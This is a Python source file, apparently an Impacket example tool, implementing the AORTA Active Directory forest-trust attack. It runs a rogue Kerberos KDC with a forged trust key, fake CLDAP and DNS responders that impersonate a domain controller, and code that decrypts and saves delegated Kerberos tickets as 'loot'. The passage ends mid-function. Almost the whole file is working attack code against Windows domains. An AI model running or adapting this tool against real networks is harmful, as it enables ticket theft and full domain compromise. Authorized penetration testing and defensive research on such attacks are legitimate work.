#!/usr/bin/env python3
# Impacket - Collection of Python classes for working with network protocols.
#
# Copyright Fortra, LLC and its affiliated companies
#
# All rights reserved.
#
# This software is provided under a slightly modified version
# of the Apache Software License. See the accompanying LICENSE file
# for more information.
#
# Description:
#   AORTA (Account Operators Replicating Trust Attack).
#   A technique (Jonas Bülow Knudsen / SpecterOps) that turns inbound forest-trust creation rights into full domain compromise.
#   Blog post: https://specterops.io/blog/2025/06/25/untrustworthy-trust-builders-account-operators-replicating-trust-attack-aorta/

from __future__ import division
from __future__ import print_function

import argparse
import calendar
import configparser
import datetime
import hashlib
import ipaddress
import logging
import os
import re
import secrets
import socket
import socketserver
import struct
import sys
import threading
import time
import uuid
from collections import OrderedDict

import dns.flags
import dns.message
import dns.name
import dns.opcode
import dns.rcode
import dns.rdataclass
import dns.rdatatype
import dns.rrset

from impacket import nt_errors, smb, smb3, version
from impacket.dcerpc.v5 import epm, lsad, transport
from impacket.dcerpc.v5.dtypes import (
    ACCESS_MASK,
    BOOLEAN,
    DWORD,
    LARGE_INTEGER,
    NTSTATUS,
    NULL,
    RPC_SID,
    RPC_UNICODE_STRING,
    STR,
    ULONG,
    WSTR,
)
from impacket.dcerpc.v5.lsad import (
    LSA_FOREST_TRUST_RECORD_TYPE,
    LSAPR_AUTH_INFORMATION,
    LSAPR_HANDLE,
    LSAPR_TRUSTED_DOMAIN_AUTH_INFORMATION,
    LSAPR_TRUSTED_DOMAIN_INFORMATION_EX,
    DCERPCSessionError,
)
from impacket.dcerpc.v5.ndr import (
    NDRCALL,
    NDRPOINTER,
    NDRSMALL,
    NDRSTRUCT,
    NDRUNION,
    NDRUniConformantArray,
    NDRUniFixedArray,
)
from impacket.dcerpc.v5.rpcrt import DCERPCException, RPC_C_AUTHN_GSS_NEGOTIATE
from impacket.examples import logger
from impacket.krb5 import crypto, types
from impacket.uuid import uuidtup_to_bin
from impacket.krb5.asn1 import (
    AP_REQ,
    KRB_CRED,
    KRB_ERROR,
    TGS_REP,
    TGS_REQ,
    Authenticator,
    EncKrbCredPart,
    EncTGSRepPart,
    EncTicketPart,
    _sequence_component,
    _sequence_optional_component,
    seq_set,
)
from impacket.krb5.ccache import (
    CCache,
    CountedOctetString,
    Credential,
    Header,
    Times,
)
from impacket.krb5.ccache import Principal as CCachePrincipal
from impacket.krb5.ccache import Ticket as CCacheTicket
from impacket.krb5.crypto import InvalidChecksum, Key, _enctype_table
from impacket.krb5.gssapi import GSS_C_DELEG_FLAG
from impacket.nt_errors import (
    STATUS_LOGON_FAILURE,
    STATUS_MORE_PROCESSING_REQUIRED,
    STATUS_SUCCESS,
)
from impacket.smbserver import SMBSERVER, getFileTime
from pyasn1.codec.der.decoder import decode as der_decode
from pyasn1.codec.der.encoder import encode as der_encode
from pyasn1.type import char, namedtype, namedval, tag, univ
from pyasn1.type.univ import noValue

try:
    from impacket.krb5.ccache import KeyBlockV4 as _KeyBlock
except ImportError:
    from impacket.krb5.ccache import KeyBlock as _KeyBlock

SITE = 'Default-First-Site-Name'
ETYPE_AES256 = 18
MAX_RECORD = 1 << 17


def deriveTrustKey(trustPassword, victimRealm, attackerRealm):
    salt = ('%skrbtgt%s' % (victimRealm.upper(), attackerRealm.upper())).encode()
    return crypto.string_to_key(crypto.Enctype.AES256, trustPassword, salt)


KEY_USAGE_TICKET = 2
KEY_USAGE_TGS_AUTHENTICATOR = 7
KEY_USAGE_TGS_REP_PART = 8

KDC_ERR_S_PRINCIPAL_UNKNOWN = 7
KDC_ERR_PADATA_TYPE_NOSUPP = 12
KDC_ERR_ETYPE_NOSUPP = 14
KRB_AP_ERR_TKT_EXPIRED = 35
KRB_AP_ERR_REPEAT = 38
KRB_AP_ERR_MODIFIED = 41
KRB_AP_ERR_BADMATCH = 45

F_FORWARDABLE = 0x40000000
F_RENEWABLE = 0x00800000
F_INITIAL = 0x00400000
F_PRE_AUTHENT = 0x00200000
F_TRANSITED_POLICY_CHECKED = 0x00080000
F_OK_AS_DELEGATE = 0x00040000
F_ENC_PA_REP = 0x00010000

FLAG_NAMES = {
    F_FORWARDABLE: 'forwardable',
    F_INITIAL: 'initial',
    F_RENEWABLE: 'renewable',
    F_PRE_AUTHENT: 'pre_authent',
    F_TRANSITED_POLICY_CHECKED: 'transited_policy_checked',
    F_OK_AS_DELEGATE: 'ok_as_delegate',
    F_ENC_PA_REP: 'enc_pa_rep',
}


def _encrypt(key, usage, plaintext):
    return _enctype_table[key.enctype].encrypt(key, usage, plaintext, None)


def _flagNames(flags):
    return [name for bit, name in FLAG_NAMES.items() if flags & bit]


def _setPrincipalName(field, names, nameType):
    field['name-type'] = nameType
    field['name-string'] = noValue
    for i, name in enumerate(names):
        field['name-string'][i] = name


def _fillKey(field, keytype, keyvalue):
    field['keytype'] = keytype
    field['keyvalue'] = keyvalue


def _fillEncryptedData(field, etype, cipher, kvno=None):
    field['etype'] = etype
    if kvno is not None:
        field['kvno'] = kvno
    field['cipher'] = cipher


def _flagsAsBits(mask):
    return [1 if mask & (1 << (31 - i)) else 0 for i in range(32)]


def _krbError(errCode, realm, sname, eText=None):
    err = KRB_ERROR()
    err['pvno'] = 5
    err['msg-type'] = 30
    err['stime'] = datetime.datetime.now(datetime.timezone.utc).strftime('%Y%m%d%H%M%SZ')
    err['susec'] = 0
    err['error-code'] = errCode
    err['realm'] = realm
    _setPrincipalName(seq_set(err, 'sname'), list(sname), 2)
    if eText:
        err['e-text'] = eText
    return der_encode(err)


class ReplayCache:
    def __init__(self, capacity=1024):
        self.capacity = capacity
        self._seen = OrderedDict()

    def seen(self, key):
        if key in self._seen:
            self._seen.move_to_end(key)
            return True
        self._seen[key] = None
        if len(self._seen) > self.capacity:
            self._seen.popitem(last=False)
        return False


class TgsError(Exception):
    def __init__(self, code, eText):
        Exception.__init__(self, eText)
        self.code = code
        self.eText = eText


class Kdc:
    def __init__(self, cfg):
        self.cfg = cfg
        self.replay = ReplayCache()

    def handleRecord(self, record):
        try:
            return self._handleTgsReq(record)
        except TgsError as err:
            logging.warning('TGS error (%d): %s' % (err.code, err.eText))
            return _krbError(err.code, self.cfg.realm, self.cfg.servicePrincipal, eText='aorta: %s' % err.eText)

    def _handleTgsReq(self, record):
        try:
            tgs, _ = der_decode(record, asn1Spec=TGS_REQ())
        except Exception as exc:
            raise TgsError(KDC_ERR_PADATA_TYPE_NOSUPP, 'malformed TGS-REQ: %s' % exc)
        if int(tgs['msg-type']) != 12:
            raise TgsError(KDC_ERR_PADATA_TYPE_NOSUPP, 'msg-type %d not TGS-REQ' % int(tgs['msg-type']))

        apReq = self._findPaTgsReq(tgs)
        ticket = apReq['ticket']

        sname = [str(s) for s in ticket['sname']['name-string']]
        if (str(ticket['realm']).upper() != self.cfg.victimRealm
                or len(sname) != 2
                or sname[0].lower() != 'krbtgt'
                or sname[1].upper() != self.cfg.realm):
            raise TgsError(KRB_AP_ERR_BADMATCH,
                           'referral ticket %s%s is not krbtgt/%s@%s' % (ticket['realm'], sname, self.cfg.realm, self.cfg.victimRealm))
        if int(ticket['enc-part']['etype']) != ETYPE_AES256:
            raise TgsError(KDC_ERR_ETYPE_NOSUPP, 'referral ticket etype %d != AES256' % int(ticket['enc-part']['etype']))

        cipher = ticket['enc-part']['cipher'].asOctets()
        try:
            ticketPlain = crypto.decrypt(self.cfg.trustKey, KEY_USAGE_TICKET, cipher)
        except Exception as exc:
            raise TgsError(KRB_AP_ERR_MODIFIED, 'referral ticket integrity check failed (wrong trust password?): %s' % exc)
        try:
            etp, _ = der_decode(ticketPlain, asn1Spec=EncTicketPart())
        except Exception as exc:
            raise TgsError(KRB_AP_ERR_MODIFIED, 'referral ticket plaintext malformed: %s' % exc)

        refFlags = int(etp['flags'].asInteger())
        tgtKey = Key(int(etp['key']['keytype']), etp['key']['keyvalue'].asOctets())
        clientName = [str(n) for n in etp['cname']['name-string']]
        clientRealm = str(etp['crealm']).upper()

        try:
            authnPlain = crypto.decrypt(tgtKey, KEY_USAGE_TGS_AUTHENTICATOR, apReq['authenticator']['cipher'].asOctets())
            authn, _ = der_decode(authnPlain, asn1Spec=Authenticator())
        except Exception as exc:
            raise TgsError(KRB_AP_ERR_MODIFIED, 'authenticator decryption failed: %s' % exc)

        authnName = [str(n) for n in authn['cname']['name-string']]
        if str(authn['crealm']).upper() != clientRealm or authnName != clientName:
            raise TgsError(KRB_AP_ERR_BADMATCH,
                           'authenticator %s@%s != ticket client %s@%s' % (authnName, authn['crealm'], clientName, clientRealm))

        replayKey = (clientRealm, tuple(clientName), str(authn['ctime']), int(authn['cusec']))
        if self.replay.seen(replayKey):
            raise TgsError(KRB_AP_ERR_REPEAT, 'replayed authenticator for %s@%s' % (clientName, clientRealm))

        self._checkTimes(etp, authn)

        body = tgs['req-body']
        reqSname = [str(s) for s in body['sname']['name-string']] if body['sname'].isValue else []
        reqRealm = str(body['realm']).upper()
        etypes = [int(e) for e in body['etype']]
        if reqRealm != self.cfg.realm:
            raise TgsError(KDC_ERR_S_PRINCIPAL_UNKNOWN, 'requested realm %s != %s' % (reqRealm, self.cfg.realm))
        if len(reqSname) != len(self.cfg.servicePrincipal) or any(
                a.lower() != b.lower() for a, b in zip(reqSname, self.cfg.servicePrincipal)):
            raise TgsError(KDC_ERR_S_PRINCIPAL_UNKNOWN,
                           'requested SPN %s != %s' % ('/'.join(reqSname) or '<none>', '/'.join(self.cfg.servicePrincipal)))
        if ETYPE_AES256 not in etypes:
            raise TgsError(KDC_ERR_ETYPE_NOSUPP, 'AES256 not offered (client offered %s)' % etypes)

        self._verifyBodyChecksum(record, authn, clientName)

        sessionKeyRaw = secrets.token_bytes(32)
        repFlags = (refFlags | F_TRANSITED_POLICY_CHECKED | F_OK_AS_DELEGATE) & ~(F_ENC_PA_REP | F_INITIAL)

        encTicket = EncTicketPart()
        _fillKey(seq_set(encTicket, 'key'), ETYPE_AES256, sessionKeyRaw)
        encTicket['flags'] = _flagsAsBits(repFlags)
        _setPrincipalName(seq_set(encTicket, 'cname'), clientName, int(etp['cname']['name-type']))
        encTicket['crealm'] = clientRealm
        transited = seq_set(encTicket, 'transited')
        transited['tr-type'] = int(etp['transited']['tr-type'])
        transited['contents'] = etp['transited']['contents'].asOctets() if etp['transited']['contents'].isValue else b''
        encTicket['authtime'] = str(etp['authtime'])
        encTicket['starttime'] = str(authn['ctime'])
        encTicket['endtime'] = str(etp['endtime'])
        if etp['renew-till'].isValue and (refFlags & F_RENEWABLE):
            encTicket['renew-till'] = str(etp['renew-till'])

        ticketCipher = _encrypt(Key(ETYPE_AES256, self.cfg.serviceKey), KEY_USAGE_TICKET, der_encode(encTicket))

        repPart = EncTGSRepPart()
        _fillKey(seq_set(repPart, 'key'), ETYPE_AES256, sessionKeyRaw)
        lr = seq_set(repPart, 'last-req')
        lr[0]['lr-type'] = 0
        lr[0]['lr-value'] = '19700101000000Z'
        repPart['nonce'] = int(body['nonce'])
        repPart['flags'] = _flagsAsBits(repFlags)
        repPart['authtime'] = str(etp['authtime'])
        repPart['starttime'] = str(authn['ctime'])
        repPart['endtime'] = str(etp['endtime'])
        if etp['renew-till'].isValue and (refFlags & F_RENEWABLE):
            repPart['renew-till'] = str(etp['renew-till'])
        repPart['srealm'] = self.cfg.realm
        _setPrincipalName(seq_set(repPart, 'sname'), list(self.cfg.servicePrincipal), 2)
        paSe = seq_set(repPart, 'encrypted_pa_data')
        paSe[0]['padata-type'] = 165
        paSe[0]['padata-value'] = struct.pack('<I', 0x18)

        if authn['subkey'].isValue:
            repKey = Key(int(authn['subkey']['keytype']), authn['subkey']['keyvalue'].asOctets())
            repEtype = repKey.enctype
        else:
            repKey = tgtKey
            repEtype = ETYPE_AES256
        repCipher = _encrypt(repKey, KEY_USAGE_TGS_REP_PART, der_encode(repPart))

        rep = TGS_REP()
        rep['pvno'] = 5
        rep['msg-type'] = 13
        _setPrincipalName(seq_set(rep, 'cname'), clientName, 1)
        rep['crealm'] = clientRealm
        repTicket = seq_set(rep, 'ticket')
        repTicket['tkt-vno'] = 5
        repTicket['realm'] = self.cfg.realm
        _setPrincipalName(seq_set(repTicket, 'sname'), list(self.cfg.servicePrincipal), 2)
        _fillEncryptedData(seq_set(repTicket, 'enc-part'), ETYPE_AES256, ticketCipher, kvno=1)
        _fillEncryptedData(seq_set(rep, 'enc-part'), repEtype, repCipher)

        principal = '%s@%s' % ('/'.join(clientName), clientRealm)
        logging.debug('TGS-REQ %s -> %s [%s]' % (principal, '/'.join(self.cfg.servicePrincipal), ', '.join(_flagNames(repFlags))))
        return der_encode(rep)

    def _findPaTgsReq(self, tgs):
        if not tgs['padata'].isValue:
            raise TgsError(KDC_ERR_PADATA_TYPE_NOSUPP, 'TGS-REQ without padata')
        for pa in tgs['padata']:
            if int(pa['padata-type']) == 1:
                try:
                    ap, _ = der_decode(pa['padata-value'], asn1Spec=AP_REQ())
                except Exception as exc:
                    raise TgsError(KDC_ERR_PADATA_TYPE_NOSUPP, 'malformed AP-REQ: %s' % exc)
                return ap
        raise TgsError(KDC_ERR_PADATA_TYPE_NOSUPP, 'no PA-TGS-REQ in padata')

    def _checkTimes(self, etp, authn):
        def toDt(s):
            return datetime.datetime.strptime(str(s), '%Y%m%d%H%M%SZ')

        try:
            ctime = toDt(authn['ctime'])
            end = toDt(etp['endtime'])
            start = toDt(etp['starttime']) if etp['starttime'].isValue else toDt(etp['authtime'])
        except Exception as exc:
            raise TgsError(KRB_AP_ERR_BADMATCH, 'unparseable ticket/authenticator times: %s' % exc)
        if ctime > end:
            raise TgsError(KRB_AP_ERR_TKT_EXPIRED, 'authenticator time %s after ticket endtime %s' % (ctime, end))
        if ctime < start:
            logging.debug('authenticator %s earlier than ticket starttime %s (tolerated)' % (ctime, start))

    def _verifyBodyChecksum(self, record, authn, clientName):
        if not authn['cksum'].isValue or int(authn['cksum']['cksumtype']) != 7:
            return
        body = _sliceReqBody(record)
        if body is None:
            return
        if hashlib.md5(body).digest() != authn['cksum']['checksum'].asOctets():
            logging.warning('req-body checksum mismatch for %s (continuing)' % '/'.join(clientName))


def _elements(buf):
    out, i = [], 0
    while i < len(buf):
        tagByte = buf[i]
        j = i + 1
        n = buf[j]
        if n & 0x80:
            k = n & 0x7F
            n = int.from_bytes(buf[j + 1:j + 1 + k], 'big')
            j += 1 + k
        else:
            j += 1
        out.append((tagByte, buf[i:j + n], buf[j:j + n]))
        i = j + n
    return out


def _sliceReqBody(record):
    try:
        outer = _elements(record)
        if len(outer) != 1:
            return None
        inner = _elements(outer[0][2])
        if len(inner) != 1 or inner[0][0] != 0x30:
            return None
        for tagByte, _whole, content in _elements(inner[0][2]):
            if tagByte == 0xA4:
                return content
    except Exception:
        return None
    return None


CLDAP_OPCODE = 0x0017
CLDAP_FLAGS = 0x13FD
CLDAP_TAIL = struct.pack('<II', 5, 0xFFFFFFFF)
TAG_SEARCH_REQUEST = 0x63


class BerError(ValueError):
    pass


def _tlv(buf, i):
    if i + 2 > len(buf):
        raise BerError('truncated TLV header')
    tagByte = buf[i]
    j = i + 1
    n = buf[j]
    if n & 0x80:
        k = n & 0x7F
        if k == 0 or j + 1 + k > len(buf):
            raise BerError('bad long-form length')
        n = int.from_bytes(buf[j + 1:j + 1 + k], 'big')
        j += 1 + k
    else:
        j += 1
    if j + n > len(buf):
        raise BerError('TLV content overruns buffer')
    return tagByte, j, j + n


def _iterSequence(content):
    out, i = [], 0
    while i < len(content):
        tagByte, c0, c1 = _tlv(content, i)
        out.append((tagByte, content[c0:c1]))
        i = c1
    return out


def _walkFilter(content, terms):
    i = 0
    while i < len(content):
        tagByte, c0, c1 = _tlv(content, i)
        body = content[c0:c1]
        if tagByte in (0xA0, 0xA1, 0xA2):
            _walkFilter(body, terms)
        elif tagByte == 0xA3:
            parts = _iterSequence(body)
            if len(parts) != 2:
                raise BerError('equalityMatch with unexpected shape')
            (t1, d1), (t2, d2) = parts
            if t1 != 0x04 or t2 != 0x04:
                raise BerError('equalityMatch values are not octet strings')
            terms[d1.decode('utf-8', 'replace').lower()] = d2
        i = c1


def _parsePing(data):
    tagByte, c0, c1 = _tlv(data, 0)
    if tagByte != 0x30 or c1 != len(data):
        raise BerError('not an LDAPMessage SEQUENCE')
    msgFields = _iterSequence(data[c0:c1])
    if len(msgFields) < 2 or msgFields[0][0] != 0x02:
        raise BerError('LDAPMessage without leading messageID')
    msgId = int.from_bytes(msgFields[0][1], 'big', signed=True)
    if not 1 <= msgId <= 0x7FFFFFFF:
        raise BerError('invalid messageID %d' % msgId)
    if msgFields[1][0] != TAG_SEARCH_REQUEST:
        raise BerError('protocolOp tag %#x is not searchRequest' % msgFields[1][0])

    fields = _iterSequence(msgFields[1][1])
    if len(fields) != 8:
        raise BerError('searchRequest has %d fields (expected 8)' % len(fields))
    baseObject, scope, _deref, _size, _time, _typesOnly, filterTlv, attrsTlv = fields
    if baseObject[0] != 0x04 or baseObject[1]:
        raise BerError('search base is not an empty octet string')
    if scope[0] != 0x0A or int.from_bytes(scope[1], 'big') != 0:
        raise BerError('search scope is not baseObject')
    if filterTlv[0] not in range(0xA0, 0xAA):
        raise BerError('invalid search filter tag')
    if attrsTlv[0] != 0x30:
        raise BerError('attribute selection is not a SEQUENCE')

    terms = {}
    _walkFilter(filterTlv[1], terms)

    attrs = []
    for t, d in _iterSequence(attrsTlv[1]):
        if t != 0x04:
            raise BerError('attribute selection item is not an octet string')
        attrs.append(d.decode('utf-8', 'replace').lower())
    if 'netlogon' not in attrs:
        raise BerError('search does not request the Netlogon attribute')
    return msgId, terms, attrs


def _encodeName(labels, offsets, blob):
    for i in range(len(labels)):
        suffix = '.'.join(labels[i:])
        ptr = offsets.get(suffix)
        if ptr is not None and ptr < 0x4000:
            blob += struct.pack('>H', 0xC000 | ptr)
            return
        offsets[suffix] = len(blob)
        blob += bytes([len(labels[i])]) + labels[i].encode()
    blob += b'\x00'


def _buildNetlogonBlob(cfg):
    blob = bytearray()
    blob += struct.pack('<HHI', CLDAP_OPCODE, 0, CLDAP_FLAGS)
    blob += cfg.domainGuid
    offsets = {}
    labelsForest = cfg.domain.split('.')
    labelsSite = cfg.site.split('.')
    _encodeName(labelsForest, offsets, blob)
    _encodeName(labelsForest, offsets, blob)
    _encodeName(cfg.dcFqdn.split('.'), offsets, blob)
    blob += bytes([len(cfg.netbiosDomain)]) + cfg.netbiosDomain.encode() + b'\x00'
    blob += bytes([len(cfg.dcName)]) + cfg.dcName.encode() + b'\x00'
    blob += b'\x00'
    _encodeName(labelsSite, offsets, blob)
    _encodeName(labelsSite, offsets, blob)
    blob += CLDAP_TAIL
    return bytes(blob)


def _der(tagBytes, content):
    n = len(content)
    if n < 0x80:
        length = bytes([n])
    else:
        raw = n.to_bytes((n.bit_length() + 7) // 8, 'big')
        length = bytes([0x80 | len(raw)]) + raw
    return tagBytes + length + content


def _octets(b):
    return _der(b'\x04', b)


def _integer(n):
    if n == 0:
        return _der(b'\x02', b'\x00')
    raw = n.to_bytes((n.bit_length() + 7) // 8, 'big')
    if raw[0] & 0x80:
        raw = b'\x00' + raw
    return _der(b'\x02', raw)


def _buildCldapResponse(msgId, cfg):
    blob = _buildNetlogonBlob(cfg)
    pa = _der(b'\x30', _octets(b'netlogon') + _der(b'\x31', _octets(blob)))
    attrs = _der(b'\x30', pa)
    entry = _der(b'\x64', _octets(b'') + attrs)
    done = _der(b'\x65', _der(b'\x0a', b'\x00') + _octets(b'') + _octets(b''))
    return _der(b'\x30', _integer(msgId) + entry) + _der(b'\x30', _integer(msgId) + done)


def cldapRespond(data, addr, cfg):
    if len(data) > 2048:
        return None
    try:
        msgId, terms, _attrs = _parsePing(data)
    except BerError as exc:
        logging.debug('CLDAP message from %s ignored (%s)' % (addr[0], exc))
        return None
    asked = terms.get('dnsdomain', b'').decode('utf-8', 'replace').upper()
    if asked not in (cfg.realm, cfg.domain.upper()):
        logging.debug('CLDAP ping from %s for foreign domain %r ignored' % (addr[0], asked))
        return None
    victimHost = terms.get('dnshostname')
    if victimHost and cfg.victimDcFqdn is None:
        cfg.victimDcFqdn = victimHost.decode('utf-8', 'replace').lower().rstrip('.')
    logging.debug('CLDAP Netlogon ping from %s (realm=%s)' % (addr[0], cfg.realm))
    return _buildCldapResponse(msgId, cfg)


DNS_TTL = 900


def _soa(cfg):
    from dns.rdtypes.ANY.SOA import SOA
    return SOA(dns.rdataclass.IN, dns.rdatatype.SOA, dns.name.from_text(cfg.dcFqdn),
               dns.name.from_text('hostmaster.' + cfg.domain), 1, 900, 600, 86400, 600)


def _srvTargetPort(qname, zone):
    try:
        labels = [label.lower() for label in qname.relativize(zone).labels]
    except dns.name.NeedAbsoluteNameOrOrigin:
        return None
    if len(labels) < 2:
        return None
    service, proto = labels[0], labels[1]
    middle = labels[2:]
    validMiddle = (not middle
                   or middle == [b'dc', b'_msdcs']
                   or (len(middle) == 2 and middle[1] == b'_sites')
                   or (len(middle) == 4 and middle[1:] == [b'_sites', b'dc', b'_msdcs']))
    if not validMiddle:
        return None
    if service == b'_kerberos' and proto in (b'_tcp', b'_udp'):
        return 88
    if service == b'_ldap' and proto == b'_tcp':
        return 389
    return None


def _buildDnsResponse(query, cfg):
    resp = dns.message.make_response(query, recursion_available=True)
    resp.flags |= dns.flags.AA
    if query.opcode() != dns.opcode.QUERY:
        resp.set_rcode(dns.rcode.NOTIMP)
        return resp
    zone = dns.name.from_text(cfg.domain)
    qname = query.question[0].name
    qtype = query.question[0].rdtype
    dcName = dns.name.from_text(cfg.dcFqdn)
    inZone = qname == zone or qname.is_subdomain(zone)
    srvPort = _srvTargetPort(qname, zone) if inZone else None
    knownName = qname in (zone, dcName) or srvPort is not None
    if not knownName:
        resp.set_rcode(dns.rcode.NXDOMAIN)
        resp.authority.append(dns.rrset.from_rdata(zone, DNS_TTL, _soa(cfg)))
        return resp
    if qtype == dns.rdatatype.A and qname in (zone, dcName):
        from dns.rdtypes.IN.A import A
        resp.answer.append(dns.rrset.from_rdata(qname, DNS_TTL, A(dns.rdataclass.IN, dns.rdatatype.A, cfg.ip)))
        return resp
    if qtype == dns.rdatatype.SRV and srvPort is not None:
        from dns.rdtypes.IN.SRV import SRV
        resp.answer.append(dns.rrset.from_rdata(qname, DNS_TTL, SRV(dns.rdataclass.IN, dns.rdatatype.SRV, 0, 100, srvPort, dcName)))
        return resp
    resp.authority.append(dns.rrset.from_rdata(zone, DNS_TTL, _soa(cfg)))
    return resp


def dnsRespond(data, addr, cfg):
    if len(data) > 4096:
        return None
    try:
        query = dns.message.from_wire(data)
    except Exception as exc:
        logging.debug('malformed DNS query from %s: %s' % (addr[0], exc))
        return None
    if len(query.question) != 1:
        return None
    answer = _buildDnsResponse(query, cfg)
    logging.debug('DNS %s %s from %s -> %s' % (dns.rdatatype.to_text(query.question[0].rdtype),
                                               query.question[0].name.to_text(), addr[0], dns.rcode.to_text(answer.rcode())))
    return answer.to_wire(max_size=4096)


MECH_NTLMSSP = '1.3.6.1.4.1.311.2.2.10'
MECH_MS_KRB5 = '1.2.840.48018.1.2.2'
MECH_KRB5 = '1.2.840.113554.1.2.2'
MECH_KRB5_USER2USER = '1.2.840.113554.1.2.2.3'


class NegResult(univ.Enumerated):
    namedValues = namedval.NamedValues(('accept_completed', 0), ('accept_incomplete', 1), ('reject', 2), ('request_mic', 3))


class MechType(univ.ObjectIdentifier):
    pass


class MechTypeList(univ.SequenceOf):
    componentType = MechType()


class NegHints(univ.Sequence):
    componentType = namedtype.NamedTypes(
        _sequence_optional_component('hintName', 0, char.GeneralString()),
        _sequence_optional_component('hintAddress', 1, univ.OctetString()),
    )


class NegTokenInit2(univ.Sequence):
    componentType = namedtype.NamedTypes(
        _sequence_component('mechTypes', 0, MechTypeList()),
        _sequence_optional_component('reqFlags', 1, univ.OctetString()),
        _sequence_optional_component('mechToken', 2, univ.OctetString()),
        _sequence_optional_component('negHints', 3, NegHints()),
        _sequence_optional_component('mechListMIC', 4, univ.OctetString()),
    )


class NegTokenInit(univ.Sequence):
    componentType = namedtype.NamedTypes(
        _sequence_component('mechTypes', 0, MechTypeList()),
        _sequence_optional_component('reqFlags', 1, univ.OctetString()),
        _sequence_optional_component('mechToken', 2, univ.OctetString()),
        _sequence_optional_component('mechListMIC', 3, univ.OctetString()),
    )


class NegTokenResp(univ.Sequence):
    componentType = namedtype.NamedTypes(
        _sequence_optional_component('negResult', 0, NegResult()),
        _sequence_optional_component('supportedMech', 1, MechType()),
        _sequence_optional_component('responseToken', 2, univ.OctetString()),
        _sequence_optional_component('mechListMIC', 3, univ.OctetString()),
    )


class NegotiationToken(univ.Choice):
    componentType = namedtype.NamedTypes(
        namedtype.NamedType('negTokenInit', NegTokenInit().subtype(explicitTag=tag.Tag(tag.tagClassContext, tag.tagFormatConstructed, 0))),
        namedtype.NamedType('negTokenResp', NegTokenResp().subtype(explicitTag=tag.Tag(tag.tagClassContext, tag.tagFormatConstructed, 1))),
    )


class GSSAPIHeader_SPNEGO_Init(univ.Sequence):
    tagSet = univ.Sequence.tagSet.tagImplicitly(tag.Tag(tag.tagClassApplication, tag.tagFormatConstructed, 0))
    componentType = namedtype.NamedTypes(
        namedtype.NamedType('tokenOid', univ.ObjectIdentifier()),
        namedtype.NamedType('innerContextToken', NegotiationToken()),
    )


class GSSAPIHeader_SPNEGO_Init2(univ.Sequence):
    tagSet = univ.Sequence.tagSet.tagImplicitly(tag.Tag(tag.tagClassApplication, tag.tagFormatConstructed, 0))
    componentType = namedtype.NamedTypes(
        namedtype.NamedType('tokenOid', univ.ObjectIdentifier()),
        _sequence_component('innerContextToken', 0, NegTokenInit2()),
    )


class GSSAPIHeader_KRB5_AP_REQ(univ.Sequence):
    tagSet = univ.Sequence.tagSet.tagImplicitly(tag.Tag(tag.tagClassApplication, tag.tagFormatConstructed, 0))
    componentType = namedtype.NamedTypes(
        namedtype.NamedType('tokenOid', univ.ObjectIdentifier()),
        namedtype.NamedType('krb5_ap_req', univ.Boolean()),
        namedtype.NamedType('apReq', AP_REQ()),
    )


class LootError(Exception):
    pass


class StaleTicketError(LootError):
    pass


def gssKrbErrorToken(realm, sname, code):
    kerr = _krbError(code, realm, tuple(sname), eText='aorta')
    oid = b'\x06\x09\x2a\x86\x48\x86\xf7\x12\x01\x02\x02'
    return _der(b'\x60', oid + b'\x03\x00' + kerr)


def _safeFilename(name):
    safe = re.sub(r'[^A-Za-z0-9$@._-]+', '_', name)
    safe = re.sub(r'\.{2,}', '_', safe)
    safe = re.sub(r'_+', '_', safe).strip('.')
    return safe or 'delegated-ticket'


def _krbCredToCcache(ticket, ticketData):
    ccache = CCache()
    ccache.headers = []
    header = Header()
    header['tag'] = 1
    header['taglen'] = 8
    header['tagdata'] = b'\xff\xff\xff\xff\x00\x00\x00\x00'
    ccache.headers.append(header)

    client = types.Principal()
    client.from_asn1(ticketData, 'prealm', 'pname')
    ccache.principal = CCachePrincipal()
    ccache.principal.fromPrincipal(client)

    server = types.Principal()
    server.from_asn1(ticketData, 'srealm', 'sname')

    credential = Credential()
    credential['client'] = ccache.principal
    tmpServer = CCachePrincipal()
    tmpServer.fromPrincipal(server)
    credential['server'] = tmpServer
    credential['is_skey'] = 0
    credential['key'] = _KeyBlock()
    credential['key']['keytype'] = int(ticketData['key']['keytype'])
    credential['key']['keyvalue'] = bytes(ticketData['key']['keyvalue'])
    credential['key']['keylen'] = len(credential['key']['keyvalue'])

    credential['time'] = Times()
    start = ticketData['starttime'] if ticketData['starttime'].isValue else ticketData['endtime']
    credential['time']['authtime'] = ccache.toTimeStamp(types.KerberosTime.from_asn1(start))
    credential['time']['starttime'] = credential['time']['authtime']
    credential['time']['endtime'] = ccache.toTimeStamp(types.KerberosTime.from_asn1(ticketData['endtime']))
    credential['time']['renew_till'] = (ccache.toTimeStamp(types.KerberosTime.from_asn1(ticketData['renew-till']))
                                        if ticketData['renew-till'].isValue else 0)
    credential['tktflags'] = ccache.reverseFlags(ticketData['flags'])
    credential['num_address'] = 0

    credential.ticket = CountedOctetString()
    credential.ticket['data'] = der_encode(ticket.clone(tagSet=CCacheTicket.tagSet, cloneValueFlag=True))
    credential.ticket['length'] = len(credential.ticket['data'])
    credential.secondTicket = CountedOctetString()
    credential.secondTicket['data'] = b''
    credential.secondTicket['length'] = 0
    ccache.credentials.append(credential)
    return ccache


def captureDelegatedTicket(mechToken, serviceKey):
    try:
        payload = der_decode(mechToken, asn1Spec=GSSAPIHeader_KRB5_AP_REQ())[0]
    except Exception as exc:
        raise LootError('no Kerberos AP-REQ in the mechToken: %s' % exc)
    apReq = payload['apReq']

    ticketSpn = '/'.join(str(n) for n in apReq['ticket']['sname']['name-string'])
    ticketRealm = str(apReq['ticket']['realm'])
    logging.debug('AP-REQ presents a ticket for %s@%s' % (ticketSpn, ticketRealm))

    etype = int(apReq['ticket']['enc-part']['etype'])
    if etype != ETYPE_AES256:
        raise LootError('ticket uses etype %d, but only AES256 (18) is minted here' % etype)
    cipher = _enctype_table[etype]
    key = Key(etype, serviceKey)
    try:
        plain = cipher.decrypt(key, 2, bytes(apReq['ticket']['enc-part']['cipher']))
    except InvalidChecksum:
        raise StaleTicketError('cannot decrypt the %s@%s ticket (the DC replayed a ticket cached under a different key). '
                               'Rerun with a fresh -attacker-dc hostname never coerced before (e.g. dcNN.%s) and coerce to '
                               'that exact name; trust and forwarder do not need redoing' % (ticketSpn, ticketRealm, ticketRealm.lower()))

    encTicketPart = der_decode(plain, asn1Spec=EncTicketPart())[0]
    sessionKey = Key(int(encTicketPart['key']['keytype']), bytes(encTicketPart['key']['keyvalue']))

    authnCipher = _enctype_table[int(apReq['authenticator']['etype'])]
    authnPlain = authnCipher.decrypt(sessionKey, 11, bytes(apReq['authenticator']['cipher']))
